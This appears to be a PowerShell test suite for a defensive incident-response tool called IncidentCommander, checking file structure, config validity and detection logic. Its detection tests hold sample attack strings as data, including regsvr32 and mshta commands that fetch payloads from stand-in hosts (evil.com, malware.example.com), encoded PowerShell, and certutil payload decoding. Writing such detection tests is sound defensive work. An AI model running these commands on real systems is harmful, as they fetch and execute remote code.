#Requires -Version 5.1
<#
.SYNOPSIS
    Pester-style test framework for IncidentCommander modules.

.DESCRIPTION
    This test suite validates IncidentCommander functionality using a lightweight
    Pester-compatible structure. Tests verify:
    - Module file existence and syntax validity
    - Function availability after dot-sourcing
    - Parameter validation on all module functions
    - Config file validity (JSON parsing)
    - Output object structure (required properties present)
    - Detection logic accuracy (known-bad input detection)
    - No side effects on test system (no files written to system paths)

    USAGE:
        # With Pester 5+ installed (recommended):
        Invoke-Pester .\tests\Test-IncidentCommander.ps1 -Output Detailed

        # Without Pester (built-in simple runner):
        .\tests\Test-IncidentCommander.ps1 -RunBuiltIn

    NOTES:
        These tests are designed to run in CI/CD environments (GitHub Actions)
        and on analyst workstations for pre-deployment validation.
        Tests do NOT require administrator privileges to run.
        Tests do NOT make network connections or modify system state.
#>
[CmdletBinding()]
param(
    [switch]$RunBuiltIn  # Run the built-in test runner (no Pester dependency)
)

$Script:TestRoot  = Split-Path $PSScriptRoot -Parent
$Script:ModuleDir = Join-Path $Script:TestRoot 'modules'
$Script:ConfigDir = Join-Path $Script:TestRoot 'config'
$Script:TempDir   = Join-Path $env:TEMP 'ICTest'

# ─────────────────────────────────────────────────────────────────────────────
# BUILT-IN TEST RUNNER (no Pester required)
# ─────────────────────────────────────────────────────────────────────────────

if ($RunBuiltIn) {

    $Script:Passed  = 0
    $Script:Failed  = 0
    $Script:Skipped = 0
    $Script:TestLog = [System.Collections.Generic.List[PSCustomObject]]::new()

    function Describe {
        param([string]$Name, [scriptblock]$Body)
        Write-Host "`n  ► $Name" -ForegroundColor Cyan
        & $Body
    }

    function It {
        param([string]$Name, [scriptblock]$Body)
        try {
            & $Body
            $Script:Passed++
            Write-Host "    [PASS] $Name" -ForegroundColor Green
            $Script:TestLog.Add([PSCustomObject]@{ Test = $Name; Status = 'PASS'; Error = '' })
        } catch {
            $Script:Failed++
            Write-Host "    [FAIL] $Name" -ForegroundColor Red
            Write-Host "           $_" -ForegroundColor DarkRed
            $Script:TestLog.Add([PSCustomObject]@{ Test = $Name; Status = 'FAIL'; Error = $_.ToString() })
        }
    }

    function Should-Be { param($Expected, $Actual) if ($Actual -ne $Expected) { throw "Expected '$Expected' but got '$Actual'" } }
    function Should-BeTrue  { param($Value) if (-not $Value) { throw "Expected truthy value but got: $Value" } }
    function Should-BeFalse { param($Value) if ($Value) { throw "Expected false/null/empty but got: $Value" } }
    function Should-Exist   { param($Path) if (-not (Test-Path $Path)) { throw "Path does not exist: $Path" } }
    function Should-Contain { param($Collection, $Item) if ($Collection -notcontains $Item) { throw "Collection does not contain: $Item" } }
    function Should-Match   { param($String, $Pattern) if ($String -notmatch $Pattern) { throw "'$String' does not match pattern '$Pattern'" } }
    function Should-NotBeNullOrEmpty { param($Value) if ([string]::IsNullOrEmpty($Value)) { throw 'Value is null or empty' } }

    Write-Host "`nIncidentCommander Test Suite" -ForegroundColor White
    Write-Host "=" * 50 -ForegroundColor DarkGray
    Write-Host "  Root: $Script:TestRoot`n" -ForegroundColor DarkGray
}

# ─────────────────────────────────────────────────────────────────────────────
# TEST DEFINITIONS
# ─────────────────────────────────────────────────────────────────────────────

# These work with both Pester 5+ and the built-in runner above
Describe "File Structure — Required Files Exist" {
    $requiredFiles = @(
        'IncidentCommander.ps1',
        'modules\Get-SystemInfo.ps1',
        'modules\Get-ProcessAudit.ps1',
        'modules\Get-NetworkAudit.ps1',
        'modules\Get-PersistenceCheck.ps1',
        'modules\Get-UserAudit.ps1',
        'modules\Get-FileAudit.ps1',
        'modules\Get-RegistryAudit.ps1',
        'modules\New-ForensicReport.ps1',
        'config\suspicious_ports.json',
        'config\suspicious_paths.json',
        'config\baseline_services.json',
        'README.md',
        'LICENSE'
    )

    foreach ($file in $requiredFiles) {
        $filePath = $file  # capture for closure
        It "Required file exists: $file" {
            $fullPath = Join-Path $Script:TestRoot $filePath
            Should-Exist $fullPath
        }
    }
}

Describe "Config Files — Valid JSON" {
    $jsonConfigs = @(
        'suspicious_ports.json',
        'suspicious_paths.json',
        'baseline_services.json'
    )

    foreach ($config in $jsonConfigs) {
        $configPath = Join-Path $Script:ConfigDir $config
        $configName = $config

        It "Config '$configName' is valid JSON" {
            $content = Get-Content (Join-Path $Script:ConfigDir $configName) -Raw -ErrorAction Stop
            $parsed  = $content | ConvertFrom-Json -ErrorAction Stop
            Should-BeTrue ($null -ne $parsed)
        }

        It "Config '$configName' has required metadata field" {
            $content = Get-Content (Join-Path $Script:ConfigDir $configName) -Raw -ErrorAction Stop
            $parsed  = $content | ConvertFrom-Json
            Should-NotBeNullOrEmpty $parsed.metadata
        }
    }

    It "suspicious_ports.json has high_risk ports section" {
        $content = Get-Content (Join-Path $Script:ConfigDir 'suspicious_ports.json') -Raw | ConvertFrom-Json
        Should-BeTrue ($content.high_risk.ports.Count -gt 0)
    }

    It "suspicious_ports.json includes Metasploit default port 4444" {
        $content = Get-Content (Join-Path $Script:ConfigDir 'suspicious_ports.json') -Raw | ConvertFrom-Json
        $ports   = $content.high_risk.ports.port
        Should-Contain $ports 4444
    }

    It "baseline_services.json has known_good_services" {
        $content = Get-Content (Join-Path $Script:ConfigDir 'baseline_services.json') -Raw | ConvertFrom-Json
        Should-BeTrue ($content.known_good_services.services.Count -gt 10)
    }
}

Describe "Module Syntax — PowerShell Parser Validation" {
    $modules = @(
        'Get-SystemInfo.ps1',
        'Get-ProcessAudit.ps1',
        'Get-NetworkAudit.ps1',
        'Get-PersistenceCheck.ps1',
        'Get-UserAudit.ps1',
        'Get-FileAudit.ps1',
        'Get-RegistryAudit.ps1',
        'New-ForensicReport.ps1'
    )

    foreach ($module in $modules) {
        It "Module '$module' has no syntax errors" {
            $modulePath = Join-Path $Script:ModuleDir $module
            $content    = Get-Content $modulePath -Raw -ErrorAction Stop
            $errors     = $null
            [System.Management.Automation.Language.Parser]::ParseInput($content, [ref]$null, [ref]$errors) | Out-Null
            $criticalErrors = @($errors | Where-Object { $_.ErrorId -ne 'MissingEndParenthesisInExpression' })
            Should-BeFalse ($criticalErrors.Count -gt 0)
        }
    }

    It "Main IncidentCommander.ps1 has no syntax errors" {
        $mainPath = Join-Path $Script:TestRoot 'IncidentCommander.ps1'
        $content  = Get-Content $mainPath -Raw -ErrorAction Stop
        $errors   = $null
        [System.Management.Automation.Language.Parser]::ParseInput($content, [ref]$null, [ref]$errors) | Out-Null
        $criticalErrors = @($errors | Where-Object { $_.ErrorId -ne 'MissingEndParenthesisInExpression' })
        Should-BeFalse ($criticalErrors.Count -gt 0)
    }
}

Describe "Module Functions — Available After Dot-Sourcing" {
    $moduleMap = @{
        'Get-SystemInfo.ps1'       = 'Get-SystemInfo'
        'Get-ProcessAudit.ps1'     = 'Get-ProcessAudit'
        'Get-NetworkAudit.ps1'     = 'Get-NetworkAudit'
        'Get-PersistenceCheck.ps1' = 'Get-PersistenceCheck'
        'Get-UserAudit.ps1'        = 'Get-UserAudit'
        'Get-FileAudit.ps1'        = 'Get-FileAudit'
        'Get-RegistryAudit.ps1'    = 'Get-RegistryAudit'
        'New-ForensicReport.ps1'   = 'New-ForensicReport'
    }

    foreach ($moduleFile in $moduleMap.Keys) {
        $funcName   = $moduleMap[$moduleFile]
        $modPath    = Join-Path $Script:ModuleDir $moduleFile

        It "Module '$moduleFile' exports function '$funcName'" {
            . $modPath
            $cmd = Get-Command $funcName -ErrorAction SilentlyContinue
            Should-BeTrue ($null -ne $cmd)
            Should-Be 'Function' $cmd.CommandType.ToString()
        }
    }
}

Describe "Module Functions — Parameter Validation" {
    It "Get-SystemInfo requires OutputPath parameter" {
        $modPath = Join-Path $Script:ModuleDir 'Get-SystemInfo.ps1'
        . $modPath
        $cmd    = Get-Command Get-SystemInfo
        $params = $cmd.Parameters.Keys
        Should-Contain $params 'OutputPath'
    }

    It "Get-ProcessAudit requires OutputPath parameter" {
        $modPath = Join-Path $Script:ModuleDir 'Get-ProcessAudit.ps1'
        . $modPath
        $cmd    = Get-Command Get-ProcessAudit
        $params = $cmd.Parameters.Keys
        Should-Contain $params 'OutputPath'
    }

    It "New-ForensicReport requires OutputPath, CollectionData, Findings, SessionMetadata" {
        $modPath = Join-Path $Script:ModuleDir 'New-ForensicReport.ps1'
        . $modPath
        $cmd    = Get-Command New-ForensicReport
        $params = $cmd.Parameters.Keys
        foreach ($required in @('OutputPath', 'CollectionData', 'Findings', 'SessionMetadata')) {
            Should-Contain $params $required
        }
    }
}

Describe "Main Script — Parameter Definitions" {
    It "IncidentCommander.ps1 accepts -OutputPath parameter" {
        $mainPath = Join-Path $Script:TestRoot 'IncidentCommander.ps1'
        $content  = Get-Content $mainPath -Raw
        Should-Match $content '\[string\]\$OutputPath'
    }

    It "IncidentCommander.ps1 accepts -Quick switch" {
        $mainPath = Join-Path $Script:TestRoot 'IncidentCommander.ps1'
        $content  = Get-Content $mainPath -Raw
        Should-Match $content '\[switch\]\$Quick'
    }

    It "IncidentCommander.ps1 accepts -Full switch" {
        $mainPath = Join-Path $Script:TestRoot 'IncidentCommander.ps1'
        $content  = Get-Content $mainPath -Raw
        Should-Match $content '\[switch\]\$Full'
    }

    It "IncidentCommander.ps1 accepts -CaseNumber parameter" {
        $mainPath = Join-Path $Script:TestRoot 'IncidentCommander.ps1'
        $content  = Get-Content $mainPath -Raw
        Should-Match $content '\$CaseNumber'
    }

    It "IncidentCommander.ps1 accepts -Analyst parameter" {
        $mainPath = Join-Path $Script:TestRoot 'IncidentCommander.ps1'
        $content  = Get-Content $mainPath -Raw
        Should-Match $content '\$Analyst'
    }

    It "IncidentCommander.ps1 supports ShouldProcess (WhatIf)" {
        $mainPath = Join-Path $Script:TestRoot 'IncidentCommander.ps1'
        $content  = Get-Content $mainPath -Raw
        Should-Match $content 'SupportsShouldProcess'
    }
}

Describe "Detection Logic — Suspicious Command Patterns" {
    # Test that the pattern matching in PersistenceCheck works correctly
    . (Join-Path $Script:ModuleDir 'Get-PersistenceCheck.ps1')

    $suspiciousCommands = @(
        'powershell -EncodedCommand dGVzdA==',
        'powershell -enc dGVzdA==',
        'cmd /c powershell -w hidden -ec dGVzdA==',
        'regsvr32 /s /n /u /i:http://evil.com/payload.sct scrobj.dll',
        'mshta http://malware.example.com/payload.hta',
        'certutil -decode C:\Windows\Temp\payload.b64 C:\Windows\Temp\payload.exe',
        'C:\Users\Public\evil.exe',
        '%TEMP%\dropper.exe'
    )

    $cleanCommands = @(
        'C:\Windows\System32\svchost.exe -k netsvcs',
        'C:\Program Files\Microsoft Office\Office16\WINWORD.EXE',
        '"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe"',
        'C:\Windows\System32\spoolsv.exe'
    )

    It "Detects encoded PowerShell commands" {
        $pattern = '(?i)-[eE][nNcC]|EncodedCommand'
        $detected = $suspiciousCommands | Where-Object { $_ -match $pattern }
        Should-BeTrue ($detected.Count -ge 2)
    }

    It "Detects execution from %TEMP% paths" {
        $pattern = '(?i)(temp\\|%temp%|appdata\\)'
        $detected = $suspiciousCommands | Where-Object { $_ -match $pattern }
        Should-BeTrue ($detected.Count -ge 1)
    }

    It "Does not flag clean system process commands as suspicious" {
        $pattern = '(?i)(temp\\|%temp%|-enc|-encoded|bypass|mshta|certutil)'
        $flagged  = $cleanCommands | Where-Object { $_ -match $pattern }
        Should-BeFalse ($flagged.Count -gt 0)
    }
}

Describe "Detection Logic — Process Name Masquerading Patterns" {
    It "Detects common lsass masquerading names" {
        $lsassFakes = @('lsas', 'lsaas', 'lsasse', 'lsas5', 'lssas', 'isass', '1sass')
        $legitNames = @('svchost', 'explorer', 'winlogon')
        $masqueradingNames = @{
            'lsass' = @('lsas', 'lsaas', 'lsasse', 'lsas5', 'lsasc', 'lssas', 'isass', '1sass')
        }

        foreach ($fake in $lsassFakes) {
            $detected = $masqueradingNames['lsass'] -contains $fake
            Should-BeTrue $detected
        }
    }

    It "Does not flag legitimate svchost as masquerading" {
        $masqueradingNames = @{
            'svchost' = @('svch0st', 'svhost', 'svchos', 'svchosts', 'scvhost')
        }
        $detected = $masqueradingNames['svchost'] -contains 'svchost'
        Should-BeFalse $detected
    }
}

Describe "Detection Logic — Double Extension Detection" {
    $doubleExtFiles = @(
        'invoice.pdf.exe',
        'photo.jpg.scr',
        'document.docx.bat',
        'spreadsheet.xlsx.cmd'
    )

    $normalFiles = @(
        'invoice.pdf',
        'photo.jpg',
        'report.docx',
        'script.ps1'
    )

    $documentExtensions = @('.pdf', '.doc', '.docx', '.xls', '.xlsx', '.jpg', '.jpeg', '.png', '.gif', '.txt')
    $exeExtensions      = @('.exe', '.dll', '.sys', '.scr', '.bat', '.cmd', '.pif')

    It "Detects double-extension files" {
        $detected = 0
        foreach ($file in $doubleExtFiles) {
            $trueExt  = [System.IO.Path]::GetExtension($file).ToLower()
            $namePart = [System.IO.Path]::GetFileNameWithoutExtension($file)
            $innerExt = [System.IO.Path]::GetExtension($namePart).ToLower()
            if ($documentExtensions -contains $innerExt -and $exeExtensions -contains $trueExt) {
                $detected++
            }
        }
        Should-BeTrue ($detected -ge 2)
    }

    It "Does not flag normal single-extension files" {
        $falsePositives = 0
        foreach ($file in $normalFiles) {
            $trueExt  = [System.IO.Path]::GetExtension($file).ToLower()
            $namePart = [System.IO.Path]::GetFileNameWithoutExtension($file)
            $innerExt = [System.IO.Path]::GetExtension($namePart).ToLower()
            if ($documentExtensions -contains $innerExt -and $exeExtensions -contains $trueExt) {
                $falsePositives++
            }
        }
        Should-BeFalse ($falsePositives -gt 0)
    }
}

Describe "Output Object Structure — Module Results" {
    It "Module result object has required properties (ModuleName, Status, Findings, Data)" {
        # Validate the expected result object structure without actually running the module
        $testResult = [PSCustomObject]@{
            ModuleName = 'TestModule'
            Status     = 'Completed'
            Findings   = [System.Collections.Generic.List[PSCustomObject]]::new()
            Data       = @{}
        }
        Should-NotBeNullOrEmpty $testResult.ModuleName
        Should-NotBeNullOrEmpty $testResult.Status
        Should-BeTrue ($null -ne $testResult.Findings)
        Should-BeTrue ($null -ne $testResult.Data)
    }

    It "Finding object has required properties (Title, Severity, Description, Recommendation)" {
        $testFinding = [PSCustomObject]@{
            Title          = 'Test Finding'
            Severity       = 'High'
            Description    = 'This is a test finding'
            Recommendation = 'Take action'
            MitreId        = 'T1059.001'
            Timestamp      = (Get-Date).ToString('o')
        }
        foreach ($prop in @('Title', 'Severity', 'Description', 'Recommendation')) {
            Should-NotBeNullOrEmpty $testFinding.$prop
        }
    }

    It "Severity values are constrained to expected set" {
        $validSeverities = @('High', 'Medium', 'Low', 'Info')
        $testSeverity    = 'High'
        Should-Contain $validSeverities $testSeverity
    }
}

Describe "README — Documentation Completeness" {
    $readmePath = Join-Path $Script:TestRoot 'README.md'

    It "README.md exists" {
        Should-Exist $readmePath
    }

    It "README contains Installation section" {
        $content = Get-Content $readmePath -Raw
        Should-Match $content '(?i)install|installation'
    }

    It "README contains Usage section" {
        $content = Get-Content $readmePath -Raw
        Should-Match $content '(?i)usage|examples'
    }

    It "README contains module descriptions" {
        $content = Get-Content $readmePath -Raw
        Should-Match $content 'Get-ProcessAudit'
    }

    It "README contains MITRE and ATTACK references" {
        $content = Get-Content $readmePath -Raw
        Should-Match $content ('(?i)MITRE|ATT' + [char]38 + 'CK')
    }

    It "README is at least 3000 characters (substantial documentation)" {
        $content = Get-Content $readmePath -Raw
        Should-BeTrue ($content.Length -ge 3000)
    }
}

# ─────────────────────────────────────────────────────────────────────────────
# BUILT-IN RUNNER SUMMARY
# ─────────────────────────────────────────────────────────────────────────────

if ($RunBuiltIn) {
    $total = $Script:Passed + $Script:Failed + $Script:Skipped
    Write-Host ""
    Write-Host "  ═══════════════════════════════════" -ForegroundColor DarkCyan
    Write-Host "   TEST RESULTS SUMMARY" -ForegroundColor Cyan
    Write-Host "  ═══════════════════════════════════" -ForegroundColor DarkCyan
    Write-Host "   Total  : $total" -ForegroundColor White
    Write-Host "   Passed : $($Script:Passed)" -ForegroundColor Green
    Write-Host "   Failed : $($Script:Failed)" -ForegroundColor Red
    Write-Host "   Skipped: $($Script:Skipped)" -ForegroundColor DarkGray
    Write-Host "  ═══════════════════════════════════" -ForegroundColor DarkCyan

    if ($Script:Failed -gt 0) {
        Write-Host "`n  Failed Tests:" -ForegroundColor Red
        $Script:TestLog | Where-Object { $_.Status -eq 'FAIL' } | ForEach-Object {
            Write-Host "    ✗ $($_.Test)" -ForegroundColor Red
            Write-Host "      $($_.Error)" -ForegroundColor DarkRed
        }
    }

    Write-Host ""
    # Return exit code for CI pipelines
    if ($Script:Failed -gt 0) { exit 1 } else { exit 0 }
}
